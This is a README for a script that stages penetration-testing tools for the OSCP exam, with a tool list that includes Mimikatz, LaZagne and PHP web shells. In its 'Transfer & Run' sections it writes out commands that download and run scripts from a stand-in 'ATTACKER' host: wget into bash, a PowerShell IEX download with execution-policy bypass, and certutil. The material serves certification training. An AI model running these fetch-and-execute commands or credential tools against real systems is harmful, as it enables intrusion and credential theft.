# Husky Tool Grabber

Pre-exam tool staging script for OSCP / PEN-200. Downloads all privesc, AD, pivoting, and web exploitation tools into `/opt/tools/` with one command.

## Quick Start

```bash
chmod +x toolbox.sh
sudo ./toolbox.sh
```

Custom path (default is `/opt/tools`):

```bash
sudo ./toolbox.sh /custom/path
```

## Directory Structure

```
/opt/tools/
├── linux/              linPEAS, pspy, exploit-suggester, LinEnum, husky-privesc
│   └── husky-privesc/  Cross-platform privesc enumeration toolkit
├── windows/            winPEAS, PowerUp, PrivescCheck, nc.exe, RunasCs, FullPowers
│   ├── potatoes/       GodPotato, PrintSpoofer, SigmaPotato, JuicyPotato
│   └── sharp/          SharpUp, Seatbelt
├── ad/                 Mimikatz, Rubeus, Certify, PowerView, kerbrute, Inveigh, LaZagne
├── web/                PHP reverse shell, p0wny-shell, wwwolf webshell
├── pivoting/           Chisel, Ligolo-ng, socat, static nmap
└── misc/
```

## Exam Day — Serve Tools

```bash
cd /opt/tools && python3 -m http.server 8000
```

---

## Husky-Privesc Usage

Cross-platform privilege escalation enumeration tool.  
Repo: [github.com/TheHuskyHacker/husky-privesc](https://github.com/TheHuskyHacker/husky-privesc)

### Transfer & Run on Linux (Bash)

```bash
wget http://ATTACKER:8000/linux/husky-privesc/privesc.sh && bash privesc.sh
```

### Transfer & Run on Linux (Python)

```bash
wget http://ATTACKER:8000/linux/husky-privesc/privesc.py && python3 privesc.py
```

### Transfer & Run on Windows (PowerShell — in-memory)

```powershell
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER:8000/linux/husky-privesc/privesc.ps1')"
```

### Transfer & Run on Windows (certutil)

```cmd
certutil -urlcache -f http://ATTACKER:8000/linux/husky-privesc/privesc.ps1 C:\Windows\Temp\privesc.ps1
powershell -ep bypass C:\Windows\Temp\privesc.ps1
```

### Quick Cheatsheet Flag

```bash
python3 privesc.py --windows
```

---

## Pip / Gem Packages (install separately)

```bash
pip install impacket              # secretsdump, psexec, getST
pip install bloodyAD              # AD object manipulation
pip install bloodhound            # Python BloodHound collector
pip install certipy-ad            # AD certificate abuse
gem install evil-winrm            # WinRM shell
sudo apt install seclists         # Wordlists
```

---

## Tool List

| Category | Tool | Description |
|----------|------|-------------|
| **Linux Privesc** | linPEAS | Automated Linux enumeration |
| | linux-exploit-suggester | Kernel exploit finder |
| | LinEnum | Classic Linux enum script |
| | lse.sh | Linux Smart Enumeration |
| | pspy32/64 | Process snooping without root |
| | PwnKit | CVE-2021-4034 PoC |
| | husky-privesc | Cross-platform privesc enum |
| **Windows Privesc** | winPEAS | Automated Windows enumeration |
| | GodPotato | Potato privesc (NET2/NET4) |
| | PrintSpoofer | Impersonation privesc |
| | SigmaPotato | Universal potato exploit |
| | JuicyPotato | DCOM-based potato exploit |
| | PowerUp.ps1 | PowerShell privesc checks |
| | PrivescCheck.ps1 | Windows privesc audit |
| | SharpUp | C# privesc checker |
| | Seatbelt | Host security survey |
| | FullPowers | Recover default service privs |
| | RunasCs | runas with credentials |
| **Active Directory** | Mimikatz | Credential dumping |
| | Rubeus | Kerberos abuse |
| | Certify | ADCS enumeration |
| | Whisker | Shadow credentials |
| | PowerView.ps1 | AD recon & enumeration |
| | Inveigh | LLMNR/NBNS poisoning |
| | kerbrute | Kerberos user enumeration |
| | pyGPOAbuse | GPO abuse |
| | LaZagne | Credential harvesting |
| **Pivoting** | Chisel | TCP/UDP tunneling |
| | Ligolo-ng | Reverse tunneling proxy |
| | socat (static) | Multipurpose relay tool |
| | nmap (static) | Static port scanner |
| **Web** | php-reverse-shell | Pentestmonkey PHP revshell |
| | p0wny-shell | PHP web shell |
| | wwwolf-webshell | PHP web shell |
